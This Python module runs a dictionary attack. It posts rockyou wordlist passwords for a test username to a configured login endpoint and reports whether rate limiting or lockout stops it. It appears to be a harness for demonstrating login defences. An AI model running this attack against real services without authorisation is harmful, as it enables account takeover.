import requests
import time

def run_dictionary_attack(config, log_callback):
    target = config["target_base_url"] + config["login_endpoint"]
    username = config["test_username"]
    wordlist_path = config["dictionary_wordlist"]
    attempts = 0
    total_checked = 0
    response_times = []

    log_callback("[ DICTIONARY ] Loading wordlist...", 0)

    try:
        with open(wordlist_path, 'r', encoding='utf-8', errors='ignore') as f:
            passwords = [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        log_callback("[ ERROR ] rockyou.txt not found in wordlists/ folder!", 0)
        return {"result": "ERROR", "reason": "Wordlist file not found"}

    log_callback(f"[ DICTIONARY ] Loaded {len(passwords):,} passwords. Starting attack...", 0)

    for password in passwords:
        attempts += 1
        total_checked += 1

        try:
            start = time.time()
            resp = requests.post(
                target,
                json={"username": username, "password": password},
                timeout=config["request_timeout_seconds"]
            )
            elapsed = time.time() - start
            response_times.append(elapsed)

            log_callback(
                f"Attempt #{attempts} | Password: '{password}' | "
                f"Response: {resp.status_code} | Time: {elapsed:.3f}s",
                attempts
            )

            # After 20 attempts, calculate estimated crack time
            if attempts == 20:
                avg_time = sum(response_times) / len(response_times)
                total_seconds = avg_time * len(passwords)
                total_days = total_seconds / 86400
                log_callback(
                    f"[ ESTIMATE ] Avg response: {avg_time:.3f}s | "
                    f"Estimated crack time for full list: {total_days:.1f} DAYS",
                    attempts
                )

            # Stop if rate limited or locked
            if resp.status_code in [429, 423]:
                reason = "Rate Limit Triggered" if resp.status_code == 429 else "Account Locked"

                # Calculate crack time estimate even if stopped early
                if response_times:
                    avg_time = sum(response_times) / len(response_times)
                    total_days = (avg_time * len(passwords)) / 86400
                    log_callback(
                        f"[ ARGON2ID PROOF ] Without rate limiting, "
                        f"full crack would take {total_days:.1f} days",
                        attempts
                    )

                return {
                    "result": "BLOCKED",
                    "attempts": attempts,
                    "reason": reason
                }

            if resp.status_code == 200:
                return {
                    "result": "BYPASSED",
                    "attempts": attempts,
                    "reason": f"Weak password found: {password}"
                }

        except Exception as e:
            log_callback(f"[ ERROR ] {str(e)}", attempts)
            return {"result": "ERROR", "attempts": attempts, "reason": str(e)}

    return {
        "result": "BLOCKED",
        "attempts": attempts,
        "reason": "All passwords exhausted — none worked"
    }